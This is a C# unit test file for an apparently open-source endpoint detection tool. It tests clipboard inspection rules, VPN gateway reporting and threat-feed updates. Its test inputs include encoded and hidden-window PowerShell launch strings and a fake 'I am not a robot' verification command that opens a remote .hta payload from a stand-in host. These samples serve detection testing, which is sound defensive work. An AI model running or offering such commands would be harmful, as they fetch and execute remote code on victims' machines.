using System.Net;
using Xunit;

namespace Edr.Core.Tests;

public class QaRound9Tests
{
    [Theory]
    [InlineData("powershell /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")]
    [InlineData("powershell -noprofile /e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")]
    [InlineData("powershell –enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")]
    [InlineData("powershell -win hidden -c Start-Process calc")]
    [InlineData("powershell -nop -window hidden -c Start-Process calc")]
    public void Hidden_or_encoded_PowerShell_is_found_with_every_parameter_spelling_PowerShell_accepts(string text)
    {
        var f = ClipboardRules.Inspect(text);
        Assert.NotNull(f);
        Assert.Equal(ClipboardRules.HiddenPowerShell, f!.Rule);
    }

    [Fact]
    public void Fake_verification_command_that_opens_a_web_payload_with_explorer_is_found()
    {
        var f = ClipboardRules.Inspect("explorer.exe \"https://cdn.example-bad.top/verify.hta\" # I am not a robot - reCAPTCHA Verification ID: 7731");
        Assert.NotNull(f);
        Assert.Equal(ClipboardRules.FakeVerification, f!.Rule);
    }

    [Fact]
    public void A_single_copy_of_a_crypto_address_is_not_reported_as_a_swap()
    {
        const string address = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq";
        var now = DateTime.Now;
        Assert.Null(ClipboardRules.Swap(null, DateTime.MinValue, address, now, ownerIsForeground: false));
        Assert.Null(ClipboardRules.Swap(address, now.AddSeconds(-1), address, now, ownerIsForeground: false));
        var swap = ClipboardRules.Swap(address, now.AddSeconds(-1), "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh", now, ownerIsForeground: false);
        Assert.NotNull(swap);
        Assert.Contains(address, swap!.Excerpt);
        Assert.DoesNotContain("twice", swap.Excerpt);
    }

    [Theory]
    [InlineData("explorer https://www.example.org/help")]
    [InlineData("explorer.exe C:\\Users\\Public\\Documents")]
    [InlineData("powershell -NoProfile -File C:\\scripts\\backup.ps1 \u2013Verbose")]
    [InlineData("pwsh -wd C:\\src -c Get-ChildItem")]
    [InlineData("powershell -Command \"Write-Output 'see /e and -w options'\"")]
    public void Everyday_commands_stay_quiet_after_the_wider_rules(string text) => Assert.Null(ClipboardRules.Inspect(text));

    [Fact]
    public void Explorer_opening_a_web_script_without_bait_is_still_download_and_run()
    {
        var f = ClipboardRules.Inspect("explorer.exe \"https://cdn.example-bad.top/run.hta\"");
        Assert.Equal(ClipboardRules.DownloadAndRun, f?.Rule);
    }

    [Fact]
    public void Vpn_gateway_that_becomes_listed_later_is_reported_again()
    {
        var seen = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
        const string key = "Office Mode|203.0.113.10";
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.New, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: false));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.None, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: false));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.NowFlagged, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: true));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.None, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: true));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.None, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: false));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.NowFlagged, Edr.Engine.NetWatch.VpnChange(seen, key, flagged: true));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.New, Edr.Engine.NetWatch.VpnChange(seen, "Office Mode|198.51.100.7", flagged: true));
        Assert.Equal(Edr.Engine.NetWatch.VpnReport.None, Edr.Engine.NetWatch.VpnChange(seen, "Office Mode|198.51.100.7", flagged: true));
    }

    private sealed class Feeds(Func<string, string> body) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) =>
            Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(body(request.RequestUri!.ToString())) });
    }

    private static string Folder()
    {
        var d = Path.Combine(Path.GetTempPath(), "freeedr-qa9", Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(d);
        return d;
    }

    [Fact]
    public async Task Update_with_too_few_entries_keeps_the_previous_list_files_and_meta()
    {
        var dir = Folder();
        try
        {
            var ipFile = Path.Combine(dir, NetFeeds.IpFileName);
            var domFile = Path.Combine(dir, NetFeeds.DomainFileName);
            File.WriteAllText(ipFile, "1.10.16.0/20\tSpamhaus DROP (IPv4)\n");
            File.WriteAllText(domFile, "evil-example.top\tHaGeZi\n");
            var ipsBefore = File.ReadAllText(ipFile);
            var domsBefore = File.ReadAllText(domFile);
            using var http = new HttpClient(new Feeds(u => u.Contains("spamhaus", StringComparison.Ordinal) ? "{\"cidr\":\"203.0.113.0/24\"}" : u.Contains("hagezi", StringComparison.Ordinal) ? "bad1.example-threat.top" : "198.51.100.211"));
            var meta = await NetFeeds.UpdateAsync(http, dir, e => e.Message, CancellationToken.None);
            Assert.StartsWith("too few entries", meta.Str("error"), StringComparison.Ordinal);
            Assert.Equal(ipsBefore, File.ReadAllText(ipFile));
            Assert.Equal(domsBefore, File.ReadAllText(domFile));
            Assert.Null(NetFeeds.ReadMeta(dir));
            var rep = NetReputation.Load(dir);
            Assert.NotNull(rep.IpListed("1.10.17.1"));
            Assert.Null(rep.IpListed("203.0.113.45"));
            Assert.Empty(Directory.GetFiles(dir, "*.tmp"));
        }
        finally
        {
            try { Directory.Delete(dir, true); }
            catch (Exception e) when (e is IOException or UnauthorizedAccessException) { }
        }
    }

    [Fact]
    public async Task Cancelled_update_leaves_the_lists_alone_and_no_temp_files()
    {
        var dir = Folder();
        try
        {
            var ipFile = Path.Combine(dir, NetFeeds.IpFileName);
            File.WriteAllText(ipFile, "1.10.16.0/20\tSpamhaus DROP (IPv4)\n");
            var before = File.ReadAllText(ipFile);
            using var cts = new CancellationTokenSource();
            using var http = new HttpClient(new Feeds(_ => { cts.Cancel(); cts.Token.ThrowIfCancellationRequested(); return ""; }));
            await Assert.ThrowsAnyAsync<OperationCanceledException>(() => NetFeeds.UpdateAsync(http, dir, e => e.Message, cts.Token));
            Assert.Equal(before, File.ReadAllText(ipFile));
            Assert.Empty(Directory.GetFiles(dir, "*.tmp"));
        }
        finally
        {
            try { Directory.Delete(dir, true); }
            catch (Exception e) when (e is IOException or UnauthorizedAccessException) { }
        }
    }
}
